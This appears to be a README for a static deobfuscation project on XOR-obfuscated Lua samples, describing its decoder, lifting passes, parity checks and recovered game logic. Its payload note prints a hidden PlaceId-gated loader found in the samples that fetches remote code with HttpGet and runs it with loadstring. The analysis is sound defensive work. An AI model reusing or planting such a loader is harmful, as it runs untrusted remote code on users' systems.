# Static deobfuscation - luaobfuscator_chaotic_good_mode

## Flavor

XHider v1.2 wrapping Lua obfuscator output. One XOR-cipher string decoder
(`local function v7(cipher, key)`, backed by `bit32.bxor`) plus light
variable renaming. No arithmetic junk, no string pool, no bytecode VM.

Decoder logic (identical in every sample, names vary per file):

```lua
for i = 1, #cipher do
    out[i] = char( bxor( byte(cipher, i, i+1),
                         byte(key, 1 + i % #key) ) % 256 )
end
return concat(out)
```

Key index is `1 + i % #key` (Lua 1-based), so byte `i` (1-based) is XORed
with `key[(i % #key)]` (0-based in Python).

## ⚠ Payload note — remote loader

All three samples contain a **PlaceId-gated remote code loader**:

```lua
pcall(function()
    local WL = { [2753915549]=true, [85211729168715]=true, ... }  -- 6 PlaceIds
    if WL[game.PlaceId] then
        loadstring(game:HttpGet("https://github.com/.../ApiNoEncodeDuyBeo"))()
    end
end)
```

Decoded in the clear by this pass. It only fires inside Roblox on one of the
whitelisted places; outside Roblox `game` is nil, the `pcall` fails and the
guard is inert. The URL is **not** fetched by anything in this repo.

## Passes (ALL STATIC — target Lua never executed)

`decrypt.py` (`python decrypt.py`, processes every `*.lua` in the folder):

1. **fibo pattern** — `while N<=LIM do print` + `v0+v1` → canonical
   fibonacci reconstruction (branch retained; current `fibo.lua` does not
   match it and falls through to pass 3).
2. **single `print(dec("...","..."))`** → decode one message, emit
   `print('<msg>')`.
3. **generic lift** (default) — locate the decoder
   (`local NAME=…bxor` alias + `local function NAME(a,b)` whose body has
   `%256`), then replace **every** `NAME("<cipher>","<key>")` call site with
   a `\ddd`-escaped Lua literal. Works for any program in this mode.

`parity_check.py` — runs original vs `.decrypted.lua` under
`E:\luau\luau.exe`, compares rc + stdout + stderr byte-for-byte.

## Per-file status (VERIFY: `python parity_check.py` → 3/3 OK)

| File | Original | `.decrypted.lua` | rc | parity | sites lifted |
|---|---:|---:|---:|---|---:|
| `7EE7E01B…3905E7.lua` | 2,581 | 1,500 | 0/0 | OK (103 B) | 23 |
| `fibo.lua` | 1,022 | 1,046 | 0/0 | OK (90 B) | 2 |
| `print_hi.lua` | 1,033 | 173 | 0/0 | OK (4 B) | 1 |

Recovered logic of `7EE7E01B…3905E7.lua` (after lift):

```lua
local sword  = { name="Sword of Light", rarity="Legendary", value=500 }
local player = { username="Builderman", level=1, inventory={} }
table.insert(player.inventory, sword)
print(string.format("%s has received: %s (%s)!",
      player.username, sword.name, sword.rarity))
local total = 0
for _, it in ipairs(player.inventory) do total = total + it.value end
print(string.format("Total inventory value for %s: %d gold.",
      player.username, total))
```

**Not lifted:** variable-name soup (`v0…v7`) and the loader block's
structure — string-level data is fully inlined.
